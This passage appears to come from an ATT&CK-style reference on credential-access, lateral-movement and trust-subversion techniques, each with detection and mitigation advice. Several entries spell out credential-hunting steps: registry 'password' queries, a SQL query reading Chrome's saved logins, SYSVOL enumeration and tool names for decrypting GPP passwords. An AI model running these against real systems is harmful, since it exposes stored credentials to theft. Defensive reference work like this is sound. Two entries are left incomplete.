Adversaries may “pass the hash” using stolen password hashes to move laterally within an environment, bypassing normal system access controls. Pass the hash (PtH) is a method of authenticating as a user without having access to the user's cleartext password. This method bypasses standard authentication steps that require a cleartext password, moving directly into the portion of the authentication that uses the password hash.
When performing PtH, valid password hashes for the account being used are captured using a Credential Access technique. Captured hashes are used with PtH to authenticate as that user. Once authenticated, PtH may be used to perform actions on local or remote systems.
Detect: Detects anomalous NTLM LogonType 3 authentications that occur without accompanying domain logon events, especially from lateral systems or involving built-in administrative tools.
Prevent:
- Update Software: Apply patch KB2871997 to Windows 7 and higher systems to limit the default access of accounts in the local administrator group.
- User Account Control: Enable pass the hash mitigations to apply UAC restrictions to local accounts on network logon.
- User Account Management: Do not allow a domain user to be in the local administrator group on multiple systems.
- Privileged Account Management: Limit credential overlap across systems to prevent the damage of credential compromise and reduce the adversary's ability to perform Lateral Movement between systems.
Read more: https://attack.mitre.org/techniques/T1550/002

## T1550.003: Use Alternate Authentication Material: Pass the Ticket
names: t1550.003; pass the ticket
Tactic: lateral movement
Adversaries may “pass the ticket” using stolen Kerberos tickets to move laterally within an environment, bypassing normal system access controls. Pass the ticket (PtT) is a method of authenticating to a system using Kerberos tickets without having access to an account's password. Kerberos authentication can be used as the first step to lateral movement to a remote system.
When performing PtT, valid Kerberos tickets for Valid Accounts are captured by OS Credential Dumping. A user's service tickets or ticket granting ticket (TGT) may be obtained, depending on the level of access. A service ticket allows for access to a particular resource, whereas a TGT can be used to request service tickets from the Ticket Granting Service (TGS) to access any resource the user has privileges to access.
Detect: Detects unauthorized Kerberos ticket injection by correlating service ticket (TGS - 4769) requests with absent corresponding account logons (4624) and prior Ticket Granting Ticket (TGT - 4768) activity.
Prevent:
- Privileged Account Management: Limit domain admin account permissions to domain controllers and limited servers.
- Password Policies: Ensure that local administrator accounts have complex, unique passwords.
- User Account Management: Do not allow a user to be a local administrator for multiple systems.
- Active Directory Configuration: To contain the impact of a previously generated golden ticket, reset the built-in KRBTGT account password twice, which will invalidate any existing golden tickets that have been created with the KRBTGT hash and other Kerberos tickets derived from it.
Read more: https://attack.mitre.org/techniques/T1550/003

## T1550.004: Use Alternate Authentication Material: Web Session Cookie
names: t1550.004; web session cookie
Tactic: lateral movement
Adversaries can use stolen session cookies to authenticate to web applications and services. This technique bypasses some multi-factor authentication protocols since the session is already authenticated.
Detect: Anomalous access to cloud web applications using session tokens without corresponding MFA/credential validation, often from unusual locations or device fingerprints.
Prevent:
- Software Configuration: Configure browsers or tasks to regularly delete persistent cookies.
Read more: https://attack.mitre.org/techniques/T1550/004

## T1552: Unsecured Credentials
names: t1552; unsecured credentials
Tactic: credential access
Adversaries may search compromised systems to find and obtain insecurely stored credentials. These credentials can be stored and/or misplaced in many locations on a system, including plaintext files (e.g. Shell History), operating system or application-specific repositories (e.g. Credentials in Registry), or other specialized files/artifacts (e.g. Private Keys).
Detect: Reading of sensitive files like .bash_history, /etc/shadow, or private key directories by unauthorized users or unusual processes.
Prevent:
- Encrypt Sensitive Information: When possible, store keys on separate cryptographic hardware instead of on the local system.
- Update Software: Apply patch KB2962486 which prevents credentials from being stored in GPPs.
- User Training: Ensure that developers and system administrators are aware of the risk associated with having plaintext passwords in software configuration files that may be left on endpoint systems or servers.
- Active Directory Configuration: Remove vulnerable Group Policy Preferences.
Read more: https://attack.mitre.org/techniques/T1552

## T1552.001: Unsecured Credentials: Credentials In Files
names: t1552.001; credentials in files
Tactic: credential access
Adversaries may search local file systems and remote file shares for files containing insecurely stored credentials. These can be files created by users to store their own credentials, shared credential stores for a group of individuals, configuration files containing passwords for a system or service, or source code/binary files containing embedded passwords.
It is possible to extract passwords from backups or saved virtual machines through OS Credential Dumping. Passwords may also be obtained from Group Policy Preferences stored on the Windows Domain Controller.
Detect: File reads or process executions involving insecurely stored credential files (e.g., config files with password fields) by non-root or anomalous users followed by ssh authentication attempts.
Prevent:
- User Training: Ensure that developers and system administrators are aware of the risk associated with having plaintext passwords in software configuration files that may be left on endpoint systems or servers.
- Audit: Preemptively search for files containing passwords and take actions to reduce the exposure risk when found.
- Restrict File and Directory Permissions: Restrict file shares to specific directories with access only to necessary users.
- Password Policies: Establish an organizational policy that prohibits password storage in files.
Read more: https://attack.mitre.org/techniques/T1552/001

## T1552.002: Unsecured Credentials: Credentials in Registry
names: t1552.002; credentials in registry
Tactic: credential access
Adversaries may search the Registry on compromised systems for insecurely stored credentials. The Windows Registry stores configuration information that can be used by the system or other programs. Adversaries may query the Registry looking for credentials and passwords that have been stored for use by other programs or services. Sometimes these credentials are used for automatic logons.
Example commands to find Registry keys related to password information:
* Local Machine Hive: reg query HKLM /f password /t REG_SZ /s
* Current User Hive: reg query HKCU /f password /t REG_SZ /s
Detect: Defenders observe command-line executions or API-based registry reads targeting sensitive paths like HKLM or HKCU with keyword filters such as 'password', 'cred', or 'logon'.
Prevent:
- Password Policies: Do not store credentials within the Registry.
- Privileged Account Management: If it is necessary that software must store credentials in the Registry, then ensure the associated accounts have limited permissions so they cannot be abused if obtained by an adversary.
- Audit: Proactively search for credentials within the Registry and attempt to remediate the risk.
Read more: https://attack.mitre.org/techniques/T1552/002

## T1552.003: Unsecured Credentials: Shell History
names: t1552.003; shell history
Tactic: credential access
Adversaries may search the command history on compromised systems for insecurely stored credentials.
On Linux and macOS systems, shells such as Bash and Zsh keep track of the commands users type on the command-line with the "history" utility. Once a user logs out, the history is flushed to the user's history file. For each user, this file resides at the same location: for example, ~/.bash_history or ~/.zsh_history. Typically, these files keep track of the user's last 1000 commands.
Detect: A process outside of interactive shell context reads ~/.bash_history directly (e.g., using cat, less, grep), often shortly after privilege escalation or user switch (su/sudo).
Prevent:
- Operating System Configuration: There are multiple methods of preventing a user's command history from being flushed to their .bash_history file, including use of the following commands:
Read more: https://attack.mitre.org/techniques/T1552/003

## T1552.004: Unsecured Credentials: Private Keys
names: t1552.004; private keys
Tactic: credential access
Adversaries may search for private key certificate files on compromised systems for insecurely stored credentials. Private cryptographic keys and certificates are used for authentication, encryption/decryption, and digital signatures. Common key and certificate file extensions include: .key, .pgp, .gpg, .ppk, .p12, .pem, .pfx, .cer, .p7b, .asc.
Adversaries may also look in common key directories, such as ~/.ssh for SSH keys on * nix-based systems or C:&#92;Users&#92;(username)&#92;.ssh&#92; on Windows. Adversary tools may also search compromised systems for file extensions relating to cryptographic keys and certificates.
When a device is registered to Entra ID, a device key and a transport key are generated and used to verify the device’s identity. An adversary with access to the device may be able to export the keys in order to impersonate the device.
Detect: User or script-based access to ~/.ssh or other directories containing private keys followed by unusual shell activity or network connections.
Prevent:
- Password Policies: Use strong passphrases for private keys to make cracking difficult.
- Restrict File and Directory Permissions: Ensure permissions are properly set on folders containing sensitive private keys to prevent unintended access.
- Audit: Ensure only authorized keys are allowed access to critical resources and audit access lists regularly.
- Encrypt Sensitive Information: When possible, store keys on separate cryptographic hardware instead of on the local system.
Read more: https://attack.mitre.org/techniques/T1552/004

## T1552.005: Unsecured Credentials: Cloud Instance Metadata API
names: t1552.005; cloud instance metadata api
Tactic: credential access
Adversaries may attempt to access the Cloud Instance Metadata API to collect credentials and other sensitive data.
Most cloud service providers support a Cloud Instance Metadata API which is a service provided to running virtual instances that allows applications to access information about the running virtual instance. Available information generally includes name, security group, and additional metadata including sensitive data such as credentials and UserData scripts that may contain additional secrets. The Instance Metadata API is provided as a convenience to assist in managing applications and is accessible by anyone who can access the instance. A cloud metadata API has been used in at least one high profile compromise.
Detect: Detects access attempts to cloud instance metadata endpoints (e.g., 169.254.169.254) from virtual machines or containerized workloads.
Prevent:
- Limit Access to Resource Over Network: Limit access to the Instance Metadata API using a host-based firewall such as iptables.
- Disable or Remove Feature or Program: Disable unnecessary metadata services and restrict or disable insecure versions of metadata services that are in use to prevent adversary access.
- Filter Network Traffic: Limit access to the Instance Metadata API.
Read more: https://attack.mitre.org/techniques/T1552/005

## T1552.006: Unsecured Credentials: Group Policy Preferences
names: t1552.006; group policy preferences
Tactic: credential access
Adversaries may attempt to find unsecured credentials in Group Policy Preferences (GPP). GPP are tools that allow administrators to create domain policies with embedded credentials. These policies allow administrators to set local accounts.
These group policies are stored in SYSVOL on a domain controller. This means that any domain user can view the SYSVOL share and decrypt the password (using the AES key that has been made public).
The following tools and scripts can be used to gather and decrypt the password file from Group Policy Preference XML files:
* Metasploit’s post exploitation module: post/windows/gather/credentials/gpp
* Get-GPPPassword
* gpprefdecrypt.py
On the SYSVOL share, adversaries may use the following command to enumerate potential GPP XML files: dir /s * .xml
Detect: Correlates file enumeration of XML files in the SYSVOL share with suspicious process execution that decodes or reads encrypted credentials embedded in Group Policy Preference files (e.g., Get-GPPPassword.ps1, gpprefdecrypt.py, Metasploit).
Prevent:
- Audit: Search SYSVOL for any existing GGPs that may contain credentials and remove them.
- Update Software: Apply patch KB2962486 which prevents credentials from being stored in GPPs.
- Active Directory Configuration: Remove vulnerable Group Policy Preferences.
Read more: https://attack.mitre.org/techniques/T1552/006

## T1552.007: Unsecured Credentials: Container API
names: t1552.007; container api
Tactic: credential access
Adversaries may gather credentials via APIs within a containers environment. APIs in these environments, such as the Docker API and Kubernetes APIs, allow a user to remotely manage their container resources and cluster components.
An adversary may access the Docker API to collect logs that contain credentials to cloud, container, and various other resources in the environment. An adversary with sufficient permissions, such as via a pod's service account, may also use the Kubernetes API to retrieve credentials from the Kubernetes API server. These credentials may include those needed for Docker API authentication or secrets from Kubernetes cluster components.
Detect: Detection correlates anomalous Docker or Kubernetes API requests with access to logs, secrets, or service accounts.
Prevent:
- Privileged Account Management: Use the principle of least privilege for privileged accounts such as the service account in Kubernetes.
- Limit Access to Resource Over Network: Limit communications with the container service to managed and secured channels, such as local Unix sockets or remote access via SSH.
- Network Segmentation: Deny direct remote access to internal systems through the use of network proxies, gateways, and firewalls.
- User Account Management: Enforce authentication and role-based access control on the container API to restrict users to the least privileges required.
Read more: https://attack.mitre.org/techniques/T1552/007

## T1552.008: Unsecured Credentials: Chat Messages
names: t1552.008; chat messages
Tactic: credential access
Adversaries may directly collect unsecured credentials stored or passed through user communication services. Credentials may be sent and stored in user chat communication applications such as email, chat services like Slack or Teams, collaboration tools like Jira or Trello, and any other services that support user communication. Users may share various forms of credentials (such as usernames and passwords, API keys, or authentication tokens) on private or public corporate internal communications channels.
Detect: Detection correlates message events in email and collaboration tools (e.g., Outlook, Teams) that contain regex-like patterns resembling credentials, API keys, or tokens.
Prevent:
- Audit: Preemptively search through communication services to find shared unsecured credentials.
- User Training: Ensure that developers and system administrators are aware of the risk associated with sharing unsecured passwords across communication services.
Read more: https://attack.mitre.org/techniques/T1552/008

## T1553: Subvert Trust Controls
names: t1553; subvert trust controls
Tactic: defense impairment
Adversaries may undermine security controls that will either warn users of untrusted activity or prevent execution of untrusted programs. Operating systems and security products may contain mechanisms to identify programs or websites as possessing some level of trust. Examples of such features would include a program being allowed to run because it is signed by a valid code signing certificate, a program prompting the user with a warning because it has an attribute set from being downloaded from the Internet, or getting an indication that you are about to connect to an untrusted site.
Detect: Detection monitors extended attribute manipulation (xattr) to strip quarantine or trust metadata, anomalous installation of root certificates in /etc/ssl or /usr/local/share/ca-certificates, and unauthorized modification of system trust stores.
Prevent:
- Execution Prevention: System settings can prevent applications from running that haven't been downloaded through the Apple Store (or other legitimate repositories) which can help mitigate some of these issues.
- Operating System Configuration: Windows Group Policy can be used to manage root certificates and the Flags value of HKLM\\SOFTWARE\\Policies\\Microsoft\\SystemCertificates\\Root\\ProtectedRoots can be set to 1 to prevent non-administrator users from making further root installations into their own HKCU certificate store.
- Privileged Account Management: Manage the creation, modification, use, and permissions associated to privileged accounts, including SYSTEM and root.
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys related to SIP and trust provider components.
Read more: https://attack.mitre.org/techniques/T1553

## T1553.001: Subvert Trust Controls: Gatekeeper Bypass
names: t1553.001; gatekeeper bypass
Tactic: defense impairment
Adversaries may modify file attributes and subvert Gatekeeper functionality to evade user prompts and execute untrusted programs. Gatekeeper is a set of technologies that act as layer of Apple’s security model to ensure only trusted applications are executed on a host. Gatekeeper was built on top of File Quarantine in Snow Leopard (10.6, 2009) and has grown to include Code Signing, security policy compliance, Notarization, and more. Gatekeeper also treats applications running for the first time differently than reopened applications.
Detect: Correlates suspicious removal or modification of the com.apple.quarantine extended attribute, manipulation of LSFileQuarantineEnabled values in Info.plist, and unexpected process execution of unsigned or non-notarized binaries.
Prevent:
- Execution Prevention: System settings can prevent applications from running that haven't been downloaded through the Apple Store which can help mitigate some of these issues.
Read more: https://attack.mitre.org/techniques/T1553/001

## T1553.002: Subvert Trust Controls: Code Signing
names: t1553.002; code signing
Tactic: defense impairment
Adversaries may create, acquire, or steal code signing materials to sign their malware or tools. Code signing provides a level of authenticity on a binary from the developer and a guarantee that the binary has not been tampered with. The certificates used during an operation may be created, acquired, or stolen by the adversary. Unlike Invalid Code Signature, this activity will result in a valid signature.
Code signing to verify software on first run can be used on modern Windows and macOS systems. It is not used on Linux due to the decentralized nature of the platform.
Code signing certificates may be used to bypass security policies that require signed code to execute on a system.
Detect: Detects execution of binaries signed with unusual or recently issued certificates, correlation of process execution with abnormal publisher metadata, and mismatched certificate chains.
Read more: https://attack.mitre.org/techniques/T1553/002

## T1553.003: Subvert Trust Controls: SIP and Trust Provider Hijacking
names: t1553.003; sip and trust provider hijacking
Tactic: defense impairment
Adversaries may tamper with SIP and trust provider components to mislead the operating system and application control tools when conducting signature validation checks. In user mode, Windows Authenticode digital signatures are used to verify a file's origin and integrity, variables that may be used to establish trust in signed code (ex: a driver with a valid Microsoft signature may be handled as safe). The signature validation process is handled via the WinVerifyTrust application programming interface (API) function, which accepts an inquiry and coordinates with the appropriate trust provider, which is responsible for validating parameters of a signature.
Detect: Detection of anomalous registry modifications to Subject Interface Packages (SIPs) or trust provider DLL mappings, unexpected loading of non-Microsoft cryptographic modules, or attempts to redirect WinVerifyTrust validation logic.
Prevent:
- Execution Prevention: Enable application control solutions such as AppLocker and/or Device Guard to block the loading of malicious SIP DLLs.
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys related to SIP and trust provider components.
- Restrict File and Directory Permissions: Restrict storage and execution of SIP DLLs to protected directories, such as C:\\Windows, rather than user directories.
Read more: https://attack.mitre.org/techniques/T1553/003

## T1553.004: Subvert Trust Controls: Install Root Certificate
names: t1553.004; install root certificate
Tactic: defense impairment
Adversaries may install a root certificate on a compromised system to avoid warnings when connecting to adversary controlled web servers. Root certificates are used in public key cryptography to identify a root certificate authority (CA). When a root certificate is installed, the system or application will trust certificates in the root's chain of trust that have been signed by the root certificate. Certificates are commonly used for establishing secure TLS/SSL communications within a web browser. When a user attempts to browse a website that presents a certificate that is not trusted an error message will be displayed to warn the user of the security risk. Depending on the security settings, the browser may not allow the user to establish a connection to the website.
Detect: Detection of unexpected additions or modifications to system-wide certificate stores or execution of commands adding certificates to trusted stores.
Prevent:
- Software Configuration: HTTP Public Key Pinning (HPKP) is one method to mitigate potential Adversary-in-the-Middle situations where and adversary uses a mis-issued or fraudulent certificate to intercept encrypted communications by enforcing use of an expected certificate.
- Operating System Configuration: Windows Group Policy can be used to manage root certificates and the Flags value of HKLM\\SOFTWARE\\Policies\\Microsoft\\SystemCertificates\\Root\\ProtectedRoots can be set to 1 to prevent non-administrator users from making further root installations into their own HKCU certificate store.
Read more: https://attack.mitre.org/techniques/T1553/004

## T1553.005: Subvert Trust Controls: Mark-of-the-Web Bypass
names: t1553.005; mark-of-the-web bypass
Tactic: defense impairment
Adversaries may abuse specific file formats to subvert Mark-of-the-Web (MOTW) controls. In Windows, when files are downloaded from the Internet, they are tagged with a hidden NTFS Alternate Data Stream (ADS) named Zone.Identifier with a specific value known as the MOTW. Files that are tagged with MOTW are protected and cannot perform certain actions. For example, starting in MS Office 10, if a MS Office file has the MOTW, it will open in Protected View. Executables tagged with the MOTW will be processed by Windows Defender SmartScreen that compares files with an allowlist of well-known executables. If the file is not known/trusted, SmartScreen will prevent the execution and warn the user not to run it.
Detect: Detects extraction or mounting of container/archive files (e.g., .iso, .vhd, .zip) that originated from the Internet but whose contained files lack Zone.Identifier MOTW tagging.
Prevent:
- Disable or Remove Feature or Program: Consider disabling auto-mounting of disk image files (i.e., .iso, .img, .vhd, and .vhdx).
- Execution Prevention: Consider blocking container file types at web and/or email gateways.
Read more: https://attack.mitre.org/techniques/T1553/005

## T1553.006: Subvert Trust Controls: Code Signing Policy Modification
names: t1553.006; code signing policy modification
Tactic: defense impairment
Adversaries may modify code signing policies to enable execution of unsigned or self-signed code. Code signing provides a level of authenticity on a program from a developer and a guarantee that the program has not been tampered with. Security controls can include enforcement mechanisms to ensure that only valid, signed code can be run on an operating system.
Detect: Monitors execution of administrative utilities (e.g., bcdedit.exe) or registry modifications that disable Driver Signature Enforcement (DSE) or enable Test Signing.
Prevent:
- Privileged Account Management: Limit the usage of local administrator and domain administrator accounts to be used for day-to-day operations that may expose them to potential adversaries.
- Boot Integrity: Use of Secure Boot may prevent some implementations of modification to code signing policies.
- Restrict Registry Permissions: Ensure proper permissions are set for the Registry to prevent users from modifying keys related to code signing policies.
Read more: https://attack.mitre.org/techniques/T1553/006

## T1554: Compromise Host Software Binary
names: t1554; compromise host software binary
Tactic: persistence
Adversaries may modify host software binaries to establish persistent access to systems. Software binaries/executables provide a wide range of system commands or services, programs, and libraries. Common software binaries are SSH clients, FTP clients, email clients, web browsers, and many other user or server applications.
Adversaries may establish persistence through modifications to host software binaries. For example, an adversary may replace or otherwise infect a legitimate application binary (or support files) with a backdoor. Since these binaries may be routinely executed by applications or the user, the adversary can leverage this for persistent access to the host. An adversary may also modify a software binary such as an SSH client in order to persistently collect credentials during logins (i.e., Modify Authentication Process).
Detect: Detects modification of system or application binaries by monitoring /usr/bin, /bin, and other privileged directories.
Prevent:
- Code Signing: Ensure all application component binaries are signed by the correct application developers.
Read more: https://attack.mitre.org/techniques/T1554

## T1555: Credentials from Password Stores
names: t1555; credentials from password stores
Tactic: credential access
Adversaries may search for common password storage locations to obtain user credentials. Passwords are stored in several places on a system, depending on the operating system or application holding the credentials. There are also specific applications and services that store passwords to make them easier for users to manage and maintain, such as password managers and cloud secrets vaults. Once credentials are obtained, they can be used to perform lateral movement and access restricted information.
Detect: Detects access to known password store files (e.g., /etc/shadow, GNOME Keyring, KWallet, browser credential databases).
Prevent:
- Privileged Account Management: Limit the number of accounts and services with permission to query information from password stores to only those required.
- Update Software: Perform regular software updates to mitigate exploitation risk.
- Password Policies: The password for the user's login keychain can be changed from the user's login password.
Read more: https://attack.mitre.org/techniques/T1555

## T1555.001: Credentials from Password Stores: Keychain
names: t1555.001
Tactic: credential access
Adversaries may acquire credentials from Keychain. Keychain (or Keychain Services) is the macOS credential management system that stores account names, passwords, private keys, certificates, sensitive application data, payment data, and secure notes. There are three types of Keychains: Login Keychain, System Keychain, and Local Items (iCloud) Keychain. The default Keychain is the Login Keychain, which stores user passwords and information. The System Keychain stores items accessed by the operating system, such as items shared among users on a host. The Local Items (iCloud) Keychain is used for items synced with Apple’s iCloud service.
Keychains can be viewed and edited through the Keychain Access application or using the command-line utility security. Keychain files are located in ~/Library/Keychains/, /Library/Keychains/, and /Network/Library/Keychains/.
Detect: Detects suspicious access to macOS Keychain files and APIs.
Prevent:
- Password Policies: The password for the user's login keychain can be changed from the user's login password.
Read more: https://attack.mitre.org/techniques/T1555/001

## T1555.002: Credentials from Password Stores: Securityd Memory
names: t1555.002; securityd memory
Tactic: credential access
An adversary with root access may gather credentials by reading securityd’s memory. securityd is a service/daemon responsible for implementing security protocols such as encryption and authorization. A privileged adversary may be able to scan through securityd's memory to find the correct sequence of keys to decrypt the user’s logon keychain. This may provide the adversary with various plaintext passwords, such as those for users, WiFi, mail, browsers, certificates, secure notes, etc.
Detect: Detects adversaries attempting to attach debuggers or memory dump utilities to credential storage daemons analogous to macOS securityd.
Read more: https://attack.mitre.org/techniques/T1555/002

## T1555.003: Credentials from Password Stores: Credentials from Web Browsers
names: t1555.003; credentials from web browsers
Tactic: credential access
Adversaries may acquire credentials from web browsers by reading files specific to the target browser. Web browsers commonly save credentials such as website usernames and passwords so that they do not need to be entered manually in the future. Web browsers typically store the credentials in an encrypted format within a credential store; however, methods exist to extract plaintext credentials from web browsers.
For example, on Windows systems, encrypted credentials may be obtained from Google Chrome by reading a database file, AppData\Local\Google\Chrome\User Data\Default\Login Data and executing a SQL query: SELECT action_url, username_value, password_value FROM logins;. The plaintext password can then be obtained by passing the encrypted credentials to the Windows API function CryptUnprotectData, which uses the victim’s cached logon credentials as the decryption key.
Detect: Detects attempts to access browser credential stores (e.g., Firefox logins.json, Chrome SQLite DB) or processes (e.g., gnome-keyring-daemon).
Prevent:
- Update Software: Regularly update web browsers, password managers, and all related software to the latest versions.
- User Account Management: Implement strict user account management policies to prevent unnecessary accounts from accessing sensitive systems.
- User Training: Provide user training on secure practices for managing credentials, including avoiding storing sensitive passwords in browsers and using password managers securely.
- Restrict Web-Based Content: Restrict or block web-based content that could be used to extract session cookies or credentials stored in browsers.
Read more: https://attack.mitre.org/techniques/T1555/003

## T1555.004: Credentials from Password Stores: Windows Credential Manager
names: t1555.004; windows credential manager
Tactic: credential access
Adversaries may acquire credentials from the Windows Credential Manager. The Credential Manager stores credentials for signing into websites, applications, and/or devices that request authentication through NTLM or Kerberos in Credential Lockers (previously known as Windows Vaults).
The Windows Credential Manager separates website credentials from application or network credentials in two lockers. As part of Credentials from Web Browsers, Internet Explorer and Microsoft Edge website credentials are managed by the Credential Manager and are stored in the Web Credentials locker. Application and network credentials are stored in the Windows Credentials locker.
Detect: Detects unauthorized access to Windows Credential Manager through anomalous process execution (vaultcmd.exe, rundll32.exe keymgr.dll), suspicious API calls (CredEnumerateA), or direct file access to Credential Locker files.
Prevent:
- Disable or Remove Feature or Program: Consider enabling the “Network access: Do not allow storage of passwords and credentials for network authentication” setting that will prevent network credentials from being stored by the Credential Manager.
Read more: https://attack.mitre.org/techniques/T1555/004

## T1555.005: Credentials from Password Stores: Password Managers
names: t1555.005; password managers
Tactic: credential access
Adversaries may acquire user credentials from third-party password managers. Password managers are applications designed to store user credentials, normally in an encrypted database. Credentials are typically accessible after a user provides a master password that unlocks the database. After the database is unlocked, these credentials may be copied to memory. These databases can be stored as files on disk.
Adversaries may acquire user credentials from password managers by extracting the master password and/or plain-text credentials from memory. Adversaries may extract credentials from memory via Exploitation for Credential Access.
Adversaries may also try brute forcing via Password Guessing to obtain the master password of a password manager.
Detect: Suspicious access to password manager vaults (KeePassXC, gnome-keyring, pass) via memory scraping or unauthorized file reads.
Prevent:
- Update Software: Regularly update web browsers, password managers, and all related software to the latest versions.
- User Account Management: Implement strict user account management policies to prevent unnecessary accounts from accessing sensitive systems.
- User Training: Provide user training on secure practices for managing credentials, including avoiding storing sensitive passwords in browsers and using password managers securely.
- Software Configuration: Consider re-locking password managers after a short timeout to limit the time plaintext credentials live in memory from decrypted databases.
Read more: https://attack.mitre.org/techniques/T1555/005

## T1555.006: Credentials from Password Stores: Cloud Secrets Management Stores
names: t1555.006; cloud secrets management stores
Tactic: credential access
Adversaries may acquire credentials from cloud-native secret management solutions such as AWS Secrets Manager, GCP Secret Manager, Azure Key Vault, and Terraform Vault.
Secrets managers support the secure centralized management of passwords, API keys, and other credential material. Where secrets managers are in use, cloud services can dynamically acquire credentials via API requests rather than accessing secrets insecurely stored in plain text files or environment variables.
Detect: Detection of suspicious access to cloud-native secret management systems (AWS Secrets Manager, GCP Secret Manager, Azure Key Vault, HashiCorp Vault).
Prevent:
- Privileged Account Management: Limit the number of cloud accounts and services with permission to query the secrets manager to only those required.
Read more: https://attack.mitre.org/techniques/T1555/006

## T1556: Modify Authentication Process
names: t1556; modify authentication process
Tactic: defense impairment, persistence, credential access
Adversaries may modify authentication mechanisms and processes to access user credentials or enable otherwise unwarranted access to accounts. The authentication process is handled by mechanisms, such as the Local Security Authentication Server (LSASS) process and the Security Accounts Manager (SAM) on Windows, pluggable authentication modules (PAM) on Unix-based systems, and authorization plugins on MacOS systems, responsible for gathering, storing, and validating credentials. By modifying an authentication process, an adversary may be able to authenticate to a service or system without using Valid Accounts.
Detect: Detects modification of PAM configuration files, unauthorized new PAM modules, and suspicious process execution accessing PAM-related binaries.
Prevent:
- Restrict Registry Permissions: Restrict Registry permissions to disallow the modification of sensitive Registry keys such as HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order.
- Multi-factor Authentication: Integrating multi-factor authentication (MFA) as part of organizational policy can greatly reduce the risk of an adversary gaining control of valid credentials that may be used for additional tactics such as initial access, lateral movement, and collecting information.
- Password Policies: Ensure that AllowReversiblePasswordEncryption property is set to disabled unless there are application requirements.
- Restrict File and Directory Permissions: Restrict write access to the /Library/Security/SecurityAgentPlugins directory.
Read more: https://attack.mitre.org/techniques/T1556

## T1556.001: Modify Authentication Process: Domain Controller Authentication
names: t1556.001; domain controller authentication
Tactic: defense impairment, persistence, credential access
Adversaries may patch the authentication process on a domain controller to bypass the typical authentication mechanisms and enable access to accounts.
Malware may be used to inject false credentials into the authentication process on a domain controller with the intent of creating a backdoor used to access any user’s account and/or credentials (ex: Skeleton Key). Skeleton key works through a patch on an enterprise domain controller authentication process (LSASS) with credentials that adversaries may use to bypass the standard authentication system. Once patched, an adversary can use the injected password to successfully authenticate as any domain user account (until the skeleton key is erased from memory by a reboot of the domain controller). Authenticated access may enable unfettered access to hosts and/or resources within single-factor authentication environments.
Detect: Detects anomalous process access to LSASS on domain controllers, suspicious module loads of authentication DLLs, and registry or file modifications indicative of Skeleton Key–style patching.
Prevent:
- Privileged Account Management: Audit domain and local accounts as well as their permission levels routinely to look for situations that could allow an adversary to gain wide access by obtaining credentials of a privileged account.
- Privileged Process Integrity: Enabled features, such as Protected Process Light (PPL), for LSA.
- Multi-factor Authentication: Integrating multi-factor authentication (MFA) as part of organizational policy can greatly reduce the risk of an adversary gaining control of valid credentials that may be used for additional tactics such as initial access, lateral movement, and collecting information.
- User Training: Train users to recognize and handle suspicious email attachments.
Read more: https://attack.mitre.org/techniques/T1556/001

## T1556.002: Modify Authentication Process: Password Filter DLL
names: t1556.002; password filter dll
Tactic: defense impairment, persistence, credential access
Adversaries may register malicious password filter dynamic link libraries (DLLs) into the authentication process to acquire user credentials as they are validated.
Windows password filters are password policy enforcement mechanisms for both domain and local accounts. Filters are implemented as DLLs containing a method to validate potential passwords against password policies. Filter DLLs can be positioned on local computers for local accounts and/or domain controllers for domain accounts. Before registering new passwords in the Security Accounts Manager (SAM), the Local Security Authority (LSA) requests validation from each registered filter. Any potential changes cannot take effect until every registered filter acknowledges validation.
Detect: Detects suspicious registration of new password filter DLLs into the authentication process.
Prevent:
- Operating System Configuration: Ensure only valid password filters are registered.
Read more: https://attack.mitre.org/techniques/T1556/002

## T1556.003: Modify Authentication Process: Pluggable Authentication Modules
names: t1556.003; pluggable authentication modules
Tactic: defense impairment, persistence, credential access
Adversaries may modify pluggable authentication modules (PAM) to access user credentials or enable otherwise unwarranted access to accounts. PAM is a modular system of configuration files, libraries, and executable files which guide authentication for many services. The most common authentication module is pam_unix.so, which retrieves, sets, and verifies account authentication information in /etc/passwd and /etc/shadow.
Adversaries may modify components of the PAM system to create backdoors. PAM components, such as pam_unix.so, can be patched to accept arbitrary adversary supplied values as legitimate credentials.
Malicious modifications to the PAM system may also be abused to steal credentials. Adversaries may infect PAM resources with code to harvest user credentials, since the values exchanged with PAM components may be plain-text since PAM does not store passwords.
Detect: Detects unauthorized modifications to PAM configuration files or shared object modules.
Prevent:
- Multi-factor Authentication: Integrating multi-factor authentication (MFA) as part of organizational policy can greatly reduce the risk of an adversary gaining control of valid credentials that may be used for additional tactics such as initial access, lateral movement, and collecting information.
- Privileged Account Management: Limit access to the root account and prevent users from modifying PAM components through proper privilege separation (ex SELinux, grsecurity, AppArmor, etc.) and limiting Privilege Escalation opportunities.
Read more: https://attack.mitre.org/techniques/T1556/003

## T1556.004: Modify Authentication Process: Network Device Authentication
names: t1556.004; network device authentication
Tactic: defense impairment, persistence, credential access
Adversaries may use Patch System Image to hard code a password in the operating system, thus bypassing of native authentication mechanisms for local accounts on network devices.
Modify System Image may include implanted code to the operating system for network devices to provide access for adversaries using a specific password. The modification includes a specific password which is implanted in the operating system image via the patch. Upon authentication attempts, the inserted code will first check to see if the user input is the password. If so, access is granted. Otherwise, the implanted code will pass the credentials on for verification of potentially valid credentials.
Detect: Detects unauthorized modification of network device authentication by correlating OS image file changes, checksum mismatches, or memory verification failures with anomalous authentication events.
Prevent:
- Privileged Account Management: Restrict administrator accounts to as few individuals as possible, following least privilege principles.
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
Read more: https://attack.mitre.org/techniques/T1556/004

## T1556.005: Modify Authentication Process: Reversible Encryption
names: t1556.005; reversible encryption
Tactic: defense impairment, persistence, credential access
An adversary may abuse Active Directory authentication encryption properties to gain access to credentials on Windows systems. The AllowReversiblePasswordEncryption property specifies whether reversible password encryption for an account is enabled or disabled. By default this property is disabled (instead storing user credentials as the output of one-way hashing functions) and should not be enabled unless legacy or other software require it.
If the property is enabled and/or a user changes their password after it is enabled, an adversary may be able to obtain the plaintext of passwords created/changed after the property was enabled. To decrypt the passwords, an adversary needs four components:
1. Encrypted password (G$RADIUSCHAP) from the Active Directory user-structure userParameters
2. 16 byte randomly-generated value (G$RADIUSCHAPKEY) also from userParameters
Detect: Detects enabling of reversible password encryption in Active Directory or Group Policy, suspicious PowerShell commands modifying AD user properties, and unusual account configuration changes correlated with policy modifications.
Prevent:
- Privileged Account Management: Audit domain and local accounts as well as their permission levels routinely to look for situations that could allow an adversary to gain wide access by obtaining credentials of a privileged account.
